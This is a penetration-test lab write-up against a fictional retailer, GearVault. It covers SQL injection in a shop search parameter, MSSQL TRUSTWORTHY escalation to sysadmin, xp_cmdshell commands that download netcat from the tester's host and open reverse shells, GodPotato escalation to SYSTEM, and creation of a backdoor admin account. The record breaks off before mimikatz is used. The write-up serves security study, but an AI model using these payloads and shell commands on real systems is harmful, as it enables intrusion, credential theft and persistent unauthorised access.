![](Pasted%20image%2020261203172148.png)

# Objective
You have been hired to conduct a penetration test against GearVault - a small outdoor and camping retailer that runs its business almost entirely through a single online shop. GearVault operates on a tight budget with a lean, part-time IT function and no dedicated security staff.

Your team learned through social engineering that admins log directly into the Domain Controller and keep their tools and maintenance scripts on it (C:\IT), and run scheduled jobs (such as nightly directory backups) from the same machine.

Your task is to start from the web shop and assess whether an attacker can gain a foothold... move laterally through the network... and eventually escalate privileges to Domain Admin.

The client has provided you with VPN access to their network, but no credentials.

# Enumeration

The lab page gives me the open ports for both hosts

## Web server
```python
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ssl/ms-wbt-server
```

## DC
```python
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn 
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
3269/tcp  open  tcpwrapped
3389/tcp  open  ssl/ms-wbt-server
5985/tcp  open  http
9389/tcp  open  mc-nmf
49664/tcp open  msrpc
49666/tcp open  msrpc
49671/tcp open  msrpc
49674/tcp open  msrpc
49675/tcp open  msrpc
49676/tcp open  ncacn_http
49699/tcp open  msrpc
49711/tcp open  msrpc
49714/tcp open  msrpc
```

From the lab description it tells me to start from the webserver and then move laterally to the DC

# HTTP (80) (Web)

![](Pasted%20image%2020261203172720.png)

Navigating to the IP shows me the domain name

![](Pasted%20image%2020261203173104.png)

There is a few different html pages here, also another subdomain `shop.gearvault.local`

Also going to `http://gearvault.local` redirects to `www`

![](Pasted%20image%2020261203173539.png)

The team page could hold some potential users

```python
markus brandt
lena brandt
sofia keller
daniel fischer
```

I have run these names through username anarchy to generate some potential users, after attempting to validate them with kerbrute none of them are valid on the domain

![](Pasted%20image%2020261203174638.png)

Looking at the contact page i find an interesting bit of info `b.brown` is a web admin!

```python
❯❯❯ nxc smb dc01.gearvault.local -u b.brown -p '' -k
SMB         dc01.gearvault.local 445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         dc01.gearvault.local 445    DC01             [-] gearvault.local\b.brown: KDC_ERR_PREAUTH_FAILED
```

This is a valid domain user, i can tell from the kerberos error

This also gives me a username format

```python
❯❯❯ nxc smb dc01.gearvault.local -u a.carter -p '' -k
SMB         dc01.gearvault.local 445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         dc01.gearvault.local 445    DC01             [-] gearvault.local\a.carter: KDC_ERR_PREAUTH_FAILED
```

The other name mentioned is also a valid user!

However there isnt actually contact functionality on this page

At this point ill move into testing `shop` subdomain

![](Pasted%20image%2020261203175055.png)

This page has much more functionality

![](Pasted%20image%2020261203175329.png)

![](Pasted%20image%2020261203175337.png)

The categories are being passed into a URL parameter

![](Pasted%20image%2020261203175822.png)

It may be vulnerable to SQLi

Ill grab the request from my proxy and place it in a file

# SQL injection -> RCE -> Reverse Shell

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch

[17:59:49] [INFO] GET parameter 'search' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
GET parameter 'search' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 49 HTTP(s) requests:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=tents%' AND 5902=5902 AND 'eszF%'='eszF

    Type: error-based
    Title: Microsoft SQL Server/Sybase AND error-based - WHERE or HAVING clause (IN)
    Payload: search=tents%' AND 3335 IN (SELECT (CHAR(113)+CHAR(106)+CHAR(98)+CHAR(98)+CHAR(113)+(SELECT (CASE WHEN (3335=3335) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(120)+CHAR(112)+CHAR(98)+CHAR(113))) AND 'VOgg%'='VOgg

    Type: stacked queries
    Title: Microsoft SQL Server/Sybase stacked queries (comment)
    Payload: search=tents%';WAITFOR DELAY '0:0:5'--

    Type: time-based blind
    Title: Microsoft SQL Server/Sybase time-based blind (IF - comment)
    Payload: search=tents%' WAITFOR DELAY '0:0:5'--

    Type: UNION query
    Title: Generic UNION query (NULL) - 6 columns
    Payload: search=tents%' UNION ALL SELECT NULL,NULL,NULL,NULL,CHAR(113)+CHAR(106)+CHAR(98)+CHAR(98)+CHAR(113)+CHAR(79)+CHAR(114)+CHAR(82)+CHAR(88)+CHAR(90)+CHAR(107)+CHAR(78)+CHAR(74)+CHAR(103)+CHAR(86)+CHAR(108)+CHAR(111)+CHAR(72)+CHAR(72)+CHAR(97)+CHAR(75)+CHAR(65)+CHAR(116)+CHAR(104)+CHAR(120)+CHAR(122)+CHAR(113)+CHAR(100)+CHAR(112)+CHAR(101)+CHAR(97)+CHAR(68)+CHAR(67)+CHAR(83)+CHAR(103)+CHAR(104)+CHAR(97)+CHAR(68)+CHAR(104)+CHAR(87)+CHAR(117)+CHAR(103)+CHAR(86)+CHAR(104)+CHAR(106)+CHAR(113)+CHAR(120)+CHAR(112)+CHAR(98)+CHAR(113),NULL-- GuPn
---
[17:59:49] [INFO] testing Microsoft SQL Server

[17:59:49] [INFO] fetching database names
available databases [5]:
[*] GearVaultShop
[*] master
[*] model
[*] msdb
[*] tempdb
```

It is vulnerable to SQL injection

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch -D GearVaultShop --tables

[18:02:27] [INFO] fetching tables for database: GearVaultShop
Database: GearVaultShop
[3 tables]
+-----------+
| customers |
| orders    |
| products  |
+-----------+
```

Ill select the non default DB and dump the tables

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch -D GearVaultShop -T customers --dump

[18:03:45] [WARNING] no clear password(s) found                                                                                                                                                                                    
Database: GearVaultShop
Table: customers
[2 entries]
+----+-------+------+-------------------+-------------+---------+-------------+--------------+------------------------+------------------------------------------------------------------+
| Id | Zip   | City | Email             | Street      | Country | FullName    | Username     | CreatedAt              | PasswordHash                                                     |
+----+-------+------+-------------------+-------------+---------+-------------+--------------+------------------------+------------------------------------------------------------------+
| 3  | 24103 | Kiel | andreajung@gmx.de | Ahornweg 18 | Germany | Andrea Jung | andreajung74 | Oct 11 2026 \xa01:39PM | 5b669647d597e68d9d3693cc7cf0de6f29b22434c0d3f94af80782ba45cc703e |
| 3  | 24103 | Kiel | andreajung@gmx.de | Ahornweg 18 | Germany | Andrea Jung | andreajung74 | Oct 11 2026  1:39PM    | 5b669647d597e68d9d3693cc7cf0de6f29b22434c0d3f94af80782ba45cc703e |
+----+-------+------+-------------------+-------------+---------+-------------+--------------+------------------------+------------------------------------------------------------------+
```

I can then dump the customers table

This is the same hash value, so ill attempt to crack it!

I dont think this hash will be helpful anyways since this is from a customers table

After looking around i dont think there is anything in this database, i think the next step will be interacting with my current permissions

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch --os-shell 

[18:14:23] [INFO] testing Microsoft SQL Server
[18:14:23] [INFO] confirming Microsoft SQL Server
[18:14:24] [INFO] the back-end DBMS is Microsoft SQL Server
web server operating system: Windows 2016 or 10 or 2019 or 2022 or 11
web application technology: ASP.NET, ASP.NET 4.0.30319, Microsoft IIS 10.0
back-end DBMS: Microsoft SQL Server 2022
[18:14:24] [INFO] fetching database names
available databases [5]:
[*] GearVaultShop
[*] master
[*] model
[*] msdb
[*] tempdb

[18:14:24] [INFO] testing if current user is DBA
[18:14:24] [WARNING] functionality requested probably does not work because the current session user is not a database administrator. You can try to use option '--dbms-cred' to execute statements as a DBA user if you were able to extract and crack a DBA password by any mean
[18:14:24] [INFO] checking if xp_cmdshell extended procedure is available, please wait..
xp_cmdshell extended procedure does not seem to be available. Do you want sqlmap to try to re-enable it? [Y/n] Y
[18:14:24] [WARNING] xp_cmdshell re-enabling failed
[18:14:24] [INFO] creating xp_cmdshell with sp_OACreate
[18:14:25] [WARNING] xp_cmdshell creation failed, probably because sp_OACreate is disabled
[18:14:25] [CRITICAL] unable to proceed without xp_cmdshell
[18:14:25] [WARNING] HTTP error codes detected during run:
500 (Internal Server Error) - 38 times

[*] ending @ 18:14:25 /2026-12-03/
```

As seen here i cannot exploit `xp_cmdshell` to get RCE

At this point ill need to switch to manual exploitation since this is as far as mssql goes

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch -D GearVaultShop -T products --dump
```

From this command i can see what the page is actually pulling from, there is 6 columns in the DB so ill got from there

![](Pasted%20image%2020261203183259.png)

As seen here i can use the 6 columns to start to form a valid query

![](Pasted%20image%2020261203183350.png)

As seen here i can use column 2 to run some queries to enumerate further

https://hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server/index.html

![](Pasted%20image%2020261203183444.png)

As seen here i am running as `shop_svc`

![](Pasted%20image%2020261203190004.png)

Going through hacktricks and trying a few things i see i am a db owner

```python
' UNION SELECT '1',CAST(IS_ROLEMEMBER('db_owner') AS VARCHAR(10)),'3','4','5','6' -- -
```

The next step is to figure out which DB i am `TRUSTWORTHY` on

![](Pasted%20image%2020261203190832.png)

The full output is cut off but i can use the source code

![](Pasted%20image%2020261203190901.png)

This shows me `TRUSTWORTHY` is on in both `GearVaultShop` and `msdb`

```python
' UNION SELECT '1',(SELECT name+':'+CAST(is_trustworthy_on AS VARCHAR(1))+',' FROM sys.databases FOR XML PATH('')),'3','4','5','6' -- -
```

I now need to get the owners of these databases that have the trustworthy bit set

![](Pasted%20image%2020261203191843.png)

Ill then check the roles and get the owner of those databases i am trustworthy on

Both are owned by `sa` which is good news, this means this is a vector to get RCE

So to try and exploit this ill attempt to use stacked queries

```python
' ; WAITFOR DELAY '0:0:5' -- -
```

Running the query above gave me a five second delay confirming that stacked queries do work here, i can use this to get RCE and drop the union select statements

![](Pasted%20image%2020261204190555.png)

```python
'; EXEC('CREATE PROCEDURE sp_elevate WITH EXECUTE AS OWNER AS BEGIN EXEC sp_addsrvrolemember ''shop_svc'',''sysadmin'' END'); EXEC sp_elevate; -- -
```

Now i will wrap the procedure creation in `EXEC` to set the `shop_svc` account to a sysadmin

![](Pasted%20image%2020261204190733.png)

```python
' UNION SELECT '1',CAST(IS_SRVROLEMEMBER('sysadmin') AS VARCHAR(10)),'3','4','5','6' -- -
```

And now ill confirm it worked and as shown by the `1` i am now a sysadmin

Now i can move on and enable `xp_cmdshell` and get RCE

![](Pasted%20image%2020261204190911.png)

```python
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; -- -
```

Now i can enable `xp_cmdshell`

![](Pasted%20image%2020261204193807.png)

```python
'; EXECUTE AS LOGIN = 'sa'; EXEC xp_cmdshell 'powershell -c wget http://192.168.211.2/nc64.exe -o C:\ProgramData\nc64.exe'; -- -
```

Ill then run the query to download nc from my server 

https://github.com/int0x33/nc.exe/blob/master/nc64.exe

```python
❯❯❯ rlwrap nc -lnvp 1337
listening on [any] 1337 ...
```

Ill then set a listener

```python
'; EXECUTE AS LOGIN = 'sa'; EXEC xp_cmdshell 'powershell -c C:\ProgramData\nc64.exe -e cmd 192.168.211.2 1337'; -- -
```

Then using powershell and the absolute path ill send a bind shell

![](Pasted%20image%2020261204195428.png)

I now have a shell as `nt service\mssqlserver`

# Administrator on web server

![](Pasted%20image%2020261204195628.png)

This user has SeImpersonate so i can use my a potato attack to get administrator on this server

https://github.com/BeichenDream/GodPotato/releases

```python
PS C:\ProgramData> wget http://192.168.211.2/GodPotato-NET4.exe -o GodPotato-NET4.exe
```

Using a webserver on my machine ill transfer it to a writable dir

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'whoami'
.\GodPotato-NET4.exe -cmd 'whoami'
[*] CombaseModule: 0x140735906840576
[*] DispatchTable: 0x140735909560856
[*] UseProtseqFunction: 0x140735908620336
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\f620191d-ff8d-4407-b44b-68f5b80ee815\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00000802-1328-ffff-b8c0-279dbb675e23
[*] DCOM obj OXID: 0x9521b1ad059f0ae4
[*] DCOM obj OID: 0x82b4bda743132f5e
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1000 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4764
nt authority\system
PS C:\ProgramData> 
```

I now have code execution as `nt authority\system`

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'net user ethan Password123! /add'
.\GodPotato-NET4.exe -cmd 'net user ethan Password123! /add'
[*] CombaseModule: 0x140735906840576
[*] DispatchTable: 0x140735909560856
[*] UseProtseqFunction: 0x140735908620336
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\67ade214-b4ee-4773-9495-bfa5daf18447\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000c402-0e68-ffff-1c25-ecc54d4e70b0
[*] DCOM obj OXID: 0xed5dfcfa2a4c7c61
[*] DCOM obj OID: 0x9ad2d1d6e5a17c12
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1000 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3884
The command completed successfully.

PS C:\ProgramData>
```

Ill start by adding a new user

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'net localgroup Administrators ethan /add'
.\GodPotato-NET4.exe -cmd 'net localgroup Administrators ethan /add'
[*] CombaseModule: 0x140735906840576
[*] DispatchTable: 0x140735909560856
[*] UseProtseqFunction: 0x140735908620336
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\ceeb7691-d03e-4350-8ca6-c80e92965383\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00008002-0b6c-ffff-718f-3a06f9cc9f19
[*] DCOM obj OXID: 0x7c5532129bf8314c
[*] DCOM obj OID: 0xddaefe222025ed98
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1000 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4200
The command completed successfully.

PS C:\ProgramData>
```

Then add that new user to the administrators group

![](Pasted%20image%2020261204201712.png)

Then ill get a session through RDP and i can get the user flag stored on the administrators desktop

![](Pasted%20image%2020261204201819.png)

# Dumping LSA using local admin

To do this ill use code execution as SYSTEM, so ill get a rev shell as SYSTEM using the netcat install on there already

```python
❯❯❯ rlwrap nc -lnvp 1338           
listening on [any] 1338 ...
```

So to start ill open another listener

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'powershell -c C:\ProgramData\nc64.exe -e powershell 192.168.211.2 1338'
.\GodPotato-NET4.exe -cmd 'powershell -c C:\ProgramData\nc64.exe -e powershell 192.168.211.2 1338'
[*] CombaseModule: 0x140708276994048
[*] DispatchTable: 0x140708279714328
[*] UseProtseqFunction: 0x140708278773808
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\cceeac64-884c-4129-83dc-90426912f9d3\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000e802-0548-ffff-ab92-b33729fe8fbe
[*] DCOM obj OXID: 0x3bcd8553ff34b813
[*] DCOM obj OID: 0x68422903aa4ace72
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1004 Token:0x588  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 6552
```

Then ill send the connection using godpotato to make sure the shell runs as SYSTEM

```python
❯❯❯ rlwrap nc -lnvp 1338
listening on [any] 1338 ...
connect to [192.168.211.2] from (UNKNOWN) [10.0.0.5] 52052
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\ProgramData> whoami
whoami
nt authority\system
PS C:\ProgramData>
```

I now have a shell as SYSTEM

Then ill just transfer mimikatz over 



